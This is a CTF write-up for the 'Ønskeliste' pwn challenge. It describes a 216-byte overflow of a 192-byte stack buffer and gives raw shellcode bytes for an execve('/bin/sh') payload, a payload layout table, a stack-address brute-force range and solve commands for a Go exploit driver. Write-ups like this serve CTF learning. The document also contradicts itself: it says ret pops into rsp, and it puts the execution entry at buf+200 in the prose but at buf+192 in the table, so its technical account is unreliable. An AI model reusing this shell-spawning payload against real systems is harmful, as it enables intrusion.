# Ønskeliste — writeup

| | |
| --- | --- |
| CTF | NC3CTF 2026 |
| CTFd id | 24 |
| Category | Pwn (tag medium) |
| Difficulty | medium |
| Points | 723 (dynamic, 1000 nominal) |
| Flag | `NC3{giving_a_shell_keeps_santa_happy}` |

## Premise

`onskeliste` is the wish-list service: it prints a banner, asks for a wish, `read`s it, and
runs a small `wishlist_pivot()` on the way out. There is a shell to be had, and the flag is
`flag.txt` next to the binary. The service is TLS on port 1337.

## Service behaviour

- `read_wish()` does `read(0, buf, 216)` into a **192-byte** buffer at `rbp-0xc0`, so the read
  covers the saved `rbp` and the return address.
- Two `memset`s then clear `buf[18..144)` and `buf[160..192)`. Only `buf[0..18)` and
  `buf[144..160)` survive, plus the region above the buffer that the read also filled.
- `wishlist_pivot()` at `0x401166` is `push rbp; mov rbp,rsp; jmp *%rsp`.

## Pivot model

`ret` pops the return address into `rsp`, so at the first instruction of the pivot `rsp` points
at the return-address slot itself. The `push rbp` writes eight bytes there and `jmp *%rsp`
starts executing at that address. Execution therefore begins at the saved-`rbp` slot, i.e.
`buf+200`, not at the buffer head.

That makes the layout a three-part loop:

| Offset | Content |
| --- | --- |
| `buf+0..18` | **head**: sets up `execve` arguments, then falls into the zeroed gap |
| `buf+18..144` | zeroed gap, executed as `add [rax],al` (`rax` points at `buf+160`) |
| `buf+144..160` | **tail**: `xor eax,eax; mov al,59; syscall` |
| `buf+160` | scratch target for the gap's `add [rax],al` |
| `buf+192` | saved `rbp` slot = **entry**: `jmp` back to `buf+0`, then padding |
| `buf+200` | return address = `0x401166`, the pivot |
| `buf+208` | `"/bin/sh\0"`, the string `rdi` is aimed at |

The head is

```
31 f6                          xor esi,esi            ; argv = NULL
31 d2                          xor edx,edx            ; envp = NULL
48 8d 05 95 00 00 00           lea rax,[rip+149]      ; -> buf+160
48 8d 3d be 00 00 00           lea rdi,[rip+190]      ; -> buf+208 "/bin/sh"
```

and the tail is

```
31 c0                          xor eax,eax
b0 3b                          mov al,59              ; SYS_execve
0f 05                          syscall
```

The entry slot is `e9 33 ff ff ff` (`jmp` back to the head) plus `90 90 90` padding, and the
`/bin/sh` string rides in the padding slot at `buf+208`. The two `lea`s are rip-relative and
are written for the buffer start, which is why the entry jump must land at `buf+0`.

Everything else in the 216-byte payload is `0x90`.

## Address

The buffer address is not leaked, so the driver walks a stack range: `0x7ffffffdd000` to
`0x7fffffffec00` in steps of 16. In practice the first probe hits, because the exec'd shell
inherits the still-buffered `cat flag.txt` line on stdin.

## Solve

```bash
set -a && . ./.env && set +a
./bin/ctf instance 24 create            # prints an ncat --ssl <host> 1337 line
GOPROXY=off go build -o bin/onskel ./`tools/go/onskel`
./bin/onskel -tls onskeliste-<hash>-ctf.challs.challenges-nc3ctf.dk 1337
```

```
stack=0x7ffffffdd000
NC3{giving_a_shell_keeps_santa_happy}
```

Re-confirmed on this session's instance `onskeliste-0f714186e51fc899-ctf` with zero misses.

## What mattered

- Reading the pivot as *three* instructions rather than two: `jmp *%rsp` after `push rbp`
  executes the saved-`rbp` slot, so the entry byte is at `buf+200` and not at the buffer start.
- Only two live ranges survive the memsets, so the code is split: argument setup at the head,
  the syscall at `buf+144`, and the string parked in the entry slot's padding.
- The gap between them is zeros, which executes as `add [rax],al` — harmless, and it walks the
  instruction pointer through to the tail.
- One write carries both the payload and the follow-up `cat flag.txt`, because `read(2)` takes
  only the first 216 bytes and leaves the rest queued for the shell.

## Artifacts

- Driver: `tools/go/onskel`/main.go` → `bin/onskel` (`-tls`, `-exec <binary>` for local runs,
  `-start`, `-end`, `-step`)
- Notes: `challenges/Ønskeliste/notes.md`
- Live capture: `tmp/onskel-flag.txt`
